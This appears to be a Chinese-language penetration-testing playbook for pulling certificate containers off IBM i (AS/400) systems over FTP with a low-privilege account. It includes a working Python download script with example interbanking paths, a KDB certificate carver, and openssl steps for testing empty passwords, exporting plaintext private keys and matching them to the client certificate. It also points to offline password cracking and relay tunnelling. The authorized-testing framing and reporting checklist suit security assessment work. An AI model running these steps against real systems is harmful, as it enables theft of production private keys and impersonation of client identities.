# IBM i / AS/400 FTP IFS 证书容器泄露：低权 profile 只读收割 pfx/p12/KDB

## 0. 前置条件与适用面

- 目标开放 `:21`，banner 形如 `220-QTCP at <SYSNAME>.` → IBM i（OS/400）自带 QTCP FTP 服务。
- 已获得**任一能登录的低权 profile**（服务账号、弱口令、应用配置/部署脚本里的明文口令均可）。不需要管理员档案。
- 网络路径可以是直连，也可以是 SOCKS / HTTP CONNECT relay（本例是自建只读 relay → CONNECT 代理 → 目标 21）。
- 工具：`python3`（标准库 ftplib 足够）、`openssl 3.x`。
- 全程**只读**：只用 `LIST` / `RETR`，不发 `PUT` / `DELE` / `RNFR` / `SITE`（NAMEFMT 除外），避免改动生产 IFS。

## 1. 这类目标的三个坑（决定成败）

1. **NAMEFMT 默认是 0**：路径被当作 `LIB/FILE MEMBER` 解析。必须先 `SITE NAMEFMT 1`，`/dir/file` 才按 IFS 解释。顺序在 `USER/PASS` 之后、任何 LIST/RETR 之前。
2. **必须 `TYPE I`**：pfx/p12/kdb 是二进制容器，ASCII 模式会把字节转换坏（大小变化、openssl 报 `not enough data`）。
3. **数据通道**：经 NAT/relay 时被动模式常被挡，先试 `PASV`，必要时 `EPSV`，再不行在 relay 侧放开回连端口范围。

## 2. 探测脚本（只读）

```python
#!/usr/bin/env python3
# as400_ftp_ifs_cert_dump.py — 只读列举/下载 IBM i (AS/400) IFS 中的证书容器。零写命令。
import argparse, hashlib, os, ftplib

def open_ftp(host, port, user, pw, timeout=30):
    f = ftplib.FTP(timeout=timeout)
    f.connect(host, port)
    print("[banner]", f.getwelcome())                  # 220-QTCP at <SYSNAME>.
    print("[login] ", f.login(user, pw))               # 期望 230 <USER> logged on.
    print("[namfmt]", f.sendcmd("SITE NAMEFMT 1"))     # 期望 250 Now using naming format "1".
    print("[type]  ", f.voidcmd("TYPE I"))             # 期望 200 Representation type is binary IMAGE.
    f.set_pasv(True)
    return f

def ls(f, path):
    print("--- LIST %s ---" % path)
    lines = []
    try:
        f.retrlines("LIST " + path, lines.append)      # 期望 250 List completed.
    except ftplib.all_errors as e:
        print("[list-error]", e)
        return lines
    for l in lines:
        print(l)                                       # 关注首列权限，如 -rwxrwxrwx
    return lines

def get(f, remote, outdir):
    os.makedirs(outdir, exist_ok=True)
    local = os.path.join(outdir, os.path.basename(remote))
    h = hashlib.sha256()
    fh = open(local, "wb")
    try:
        def cb(b):
            fh.write(b); h.update(b)
        resp = f.retrbinary("RETR " + remote, cb, blocksize=32768)  # 期望 150 ... / 226 Transfer complete.
    finally:
        fh.close()
    print("[retr] %s -> %s %dB sha256=%s resp=%s" %
          (remote, local, os.path.getsize(local), h.hexdigest(), resp))
    return local

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("host"); ap.add_argument("user"); ap.add_argument("pw")
    ap.add_argument("--port", type=int, default=21)
    ap.add_argument("--out", default="./loot")
    ap.add_argument("--list", action="append", default=[])
    ap.add_argument("--get", action="append", default=[])
    a = ap.parse_args()
    f = open_ftp(a.host, a.port, a.user, a.pw)
    for p in a.list: ls(f, p)
    for p in a.get:  get(f, p, a.out)
    f.quit()
```

跑法：

```bash
python3 as400_ftp_ifs_cert_dump.py <HOST> '<USER>' '<PASS>' \
  --list /            --list /WORK --list /WORK/ATETS --list /WORK/ATEQA \
  --list /INTERBANKING --list /INTERBANKING/PR \
  --get  /WORK/ATETS/341.pfx \
  --get  /WORK/ATEQA/<client>.pfx \
  --get  /INTERBANKING/PR/DPS341.KDB
```

**判据（硬信号）**

- 登录 `230 <USER> logged on.`
- `SITE NAMEFMT 1` → `250 Now using naming format "1".`
- `LIST /x` → `250 List completed.`，返回类 Unix 长格式；`-rwxrwxrwx` 或属主全开 = 世界可读线索。
- `RETR` → `150 Sending file ...` 紧接着 `226 Transfer complete.`，**本地字节数 == LIST 显示大小**，sha256 记录留证。

> 权限位只是线索，**唯一硬判据是低权账号 RETR 成功且字节数吻合**。

## 3. 判断容器性质与私钥是否可用（逐文件判，不要按批次下结论）

```bash
# PKCS#12
openssl pkcs12 -info -in 341.pfx -passin pass: -nomacver -noout 2>&1 | head -40
```

- 出现 `Shrouded Keybag: PBES2, PBKDF2, AES-256-CBC, Iteration 10000` → 确含加密私钥。
- **空口令（`-passin pass:`）rc=0 且无 `Mac verify error` → 该容器零口令保护，直接进 §7 导出私钥**（这是单个文件的事实，**不能外推**到同目录其它文件）。
- 空口令报 `Mac verify error: invalid password?` → 该文件有口令保护。
- 只有 `Bag Attributes` / `Certificate bag` 而无 keybag → 纯证书，价值下降。
- 口令线索优先去**同目录 README/部署脚本/应用配置**找，再考虑口令字典（见 kb:pkcs12-pfx-offline-weakpass-mac-oracle）；不要无脑硬撞生产 keystore。
- 解析证书（即使私钥加密也能读）：

```bash
openssl pkcs12 -in 341.pfx -nokeys -passin pass: 2>/dev/null | openssl x509 -noout -subject -serial -dates
```

> 踩过的坑：同一批 8 个 pfx 里，7 个空口令报 `Mac verify error`、1 个空口令直接通过。若只抽 1 个文件判断就下"全批有口令"的结论，会漏掉真正的零保护容器。**每个文件都跑一次空口令探测。**

## 4. IBM CMS KDB（不是 PKCS#12，openssl 不能直接读）

KDB 是 IBM CMS 结构，需先切出内部 DER 证书再喂 openssl：

```python
# carve_der_certs.py <kdb> <outdir>
import sys, os
d = open(sys.argv[1], "rb").read(); out = sys.argv[2]; os.makedirs(out, exist_ok=True)
i = n = 0
while True:
    i = d.find(b"\x30\x82", i)
    if i < 0: break
    ln = int.from_bytes(d[i+2:i+4], "big")
    blob = d[i:i+4+ln]
    open(os.path.join(out, "cand_%03d.der" % n), "wb").write(blob)
    n += 1; i += 4
print("candidates:", n)
```

```bash
python3 carve_der_certs.py DPS341.KDB ./kdb_certs
for f in ./kdb_certs/*.der; do
  openssl x509 -inform DER -in "$f" -noout -subject -serial -dates 2>/dev/null && echo "  ^ $f"
done
```

命中的 subject/serial/有效期即证明该客户端证书身份已明文可读（例如 `O=<ORG>, OU=<OU>, CN=<client-id>`, `serial=<hex>`, `notBefore/notAfter`）。这已足够证明"生产集成身份的证书材料对低权账号可读"。

## 5. 常见失败原因

| 现象 | 原因 | 处理 |
|---|---|---|
| `550 ... No such file or directory`，或路径被拆成库/成员 | 没发 `SITE NAMEFMT 1`，或发在 `USER` 之前 | 登录成功后立刻发，再 LIST/RETR |
| `425 Can't open data connection` / 传输卡住 | 被动模式被 NAT/relay 挡，或回连地址是内网 | 试 `PASV`/`EPSV`；relay 侧放行回连端口；或改主动模式 |
| 下载完 openssl 报 `not enough data` / 文件变小 | 忘设 `TYPE I`，二进制被 ASCII 转换 | 重连，`SITE NAMEFMT 1` + `TYPE I` 后再 RETR |
| 目录能列，单个文件 `550` | 该 profile 对此对象无 *R 权限 | 换目录/换 profile，不要下结论说"不可读" |
| ftplib 直连不通，只能走 SOCKS/HTTP CONNECT | 数据通道也要走隧道 | 自行完成 CONNECT/SOCKS5 握手后把 socket 交给 ftplib（`connect()` 后替换 `f.sock`），并确保 data 连接同样经隧道 |
| 空口令报 MAC 错误 | **该文件**有口令 | 去配置/部署脚本/同目录文档找口令，或转离线爆破；**不要因此判定整批都有口令**，换下一个文件继续试空口令 |
| 空口令通过就以为拿到私钥，但导出报 `Error outputting keys` | MAC 已过，问题在解密/导出环节；也可能是口令其实不对但容器无 MAC | 先 `-noout -info` 看有无 `MAC:` 行；再 `-nodes -out bundle.pem` 看 rc 与 `BEGIN PRIVATE KEY`；无 MAC 容器走解密结构校验（见 §6） |
| 导出的私钥与证书 modulus 不一致 → 以为假命中 | 比的是 PEM 里第一张证书，那不是叶子 | 逐张证书比对（§7.3） |

## 6. 结论口径（避免夸大，也别漏报）

- **成立（high）**：容器零口令通过（或口令已还原），且 `-nodes` 导出的私钥 modulus 与叶子证书一致 → 私钥已完全泄露。可写"该集成客户端身份的私钥已泄露"；再做一次授权范围内的 mTLS 握手才写"可冒充客户端身份"。
- **成立（medium）**：低权 profile 可完整下载容器，但**该文件**私钥仍受口令保护且未还原 → 只写"生产集成身份的证书/密钥容器对低权账号可读，证书身份字段明文可得"，不要写"接管 mTLS"。
- **未成立**：私钥明文（没做 modulus 比对或没导出成功时不下此结论）。
- 注意：同一目录/同一批容器中**各文件的保护强度可能不同**，severity 按逐个文件的实际结论汇总，最高者决定本条严重度。

## 7. 零口令（空口令）容器：不需要还原，一次命令导出私钥

前提：容器已在本地（来源见 §2），且 §3 的空口令探测通过（rc=0、无 `Mac verify error`）。

```bash
# 7.1 确认零口令 + 看清 bag 结构（硬信号：无 "Mac verify error"）
openssl pkcs12 -in a.pfx -passin pass: -noout -info
# 期望：
#   MAC: sha256, Iteration 10000
#   MAC length: 32, salt length: 20
#   PKCS7 Data
#   Shrouded Keybag: PBES2, PBKDF2, AES-256-CBC, Iteration 10000
# 若报 "Mac verify error: invalid password?" → 不是零口令，走口令还原路线

# 7.2 解密并导出明文私钥 + 证书
openssl pkcs12 -in a.pfx -passin pass: -nodes -out bundle.pem
# rc=0；bundle.pem 同时含 -----BEGIN PRIVATE KEY-----（Private-Key: 2048 bit, 2 primes）
# 与 -----BEGIN CERTIFICATE-----

# 7.3 证明私钥可用：私钥 modulus 与叶子证书 modulus 一致
openssl x509 -in bundle.pem -noout -modulus | md5sum
openssl rsa  -in bundle.pem -noout -modulus | md5sum
# 两个 md5 相同 → 私钥属于该客户端证书
# 若 PEM 内有多张证书，逐张比对（第一张常是上级/预置证书，直接比会误判不匹配）：
csplit -z -f cert_ -b '%02d.pem' bundle.pem '/-----BEGIN CERTIFICATE-----/' '{*}'
for c in cert_*.pem; do
  [ -s "$c" ] || continue
  m=$(openssl x509 -in "$c" -noout -modulus 2>/dev/null | openssl md5)
  k=$(openssl rsa  -in bundle.pem -noout -modulus 2>/dev/null | openssl md5)
  [ "$m" = "$k" ] && echo "MATCH $c" && openssl x509 -in "$c" -noout -subject -serial -dates
done

# 7.4 身份与有效期（写报告用）
openssl x509 -in bundle.pem -noout -subject -issuer -serial -dates
```

**阴性对照（必做，区分"零口令"和"容器无 MAC 无条件放行"）**

- 同一容器用任意错口令跑一次：`openssl pkcs12 -in a.pfx -passin pass:wrongpw -noout -info` → 必须 rc=1 且 `Mac verify error: invalid password?`。
- 同批其它容器用空口令跑：应报 Mac 错误。本环境 8 个容器里仅 1 个空口令通过、另 7 个均报 `Mac verify error: invalid password?`——既证明命中真实，也证明 openssl 不是无条件放行。
- 若错口令也 rc=0 且输出无 `MAC:` 行 → 容器无 MAC，本判据失效，改用 §7.2 解密后 PKCS#8 结构与 `openssl rsa -check` 校验。

## 8. 取证清单

- 每次 LIST 的原始输出（含权限位、大小、mtime、属主）
- 每个 RETR 的本地文件 + `sha256sum` + 大小
- `openssl pkcs12 -info` 输出（keybag 类型 / 空口令结果），**逐文件都有**
- 零口令命中时：`-nodes` 导出 rc、`BEGIN PRIVATE KEY` 数量、私钥与叶子证书 modulus md5 对比
- 阴性对照原文：同容器错口令 `Mac verify error`、同批其它容器空口令 `Mac verify error`
- KDB 切出的 DER 证书 `openssl x509` 输出（subject/serial/dates）
- 登录与命令回显（230/250/226），证明全程只读
- 证书身份字段在报告中脱敏（客户名、CN、serial 按需打码），私钥不落报告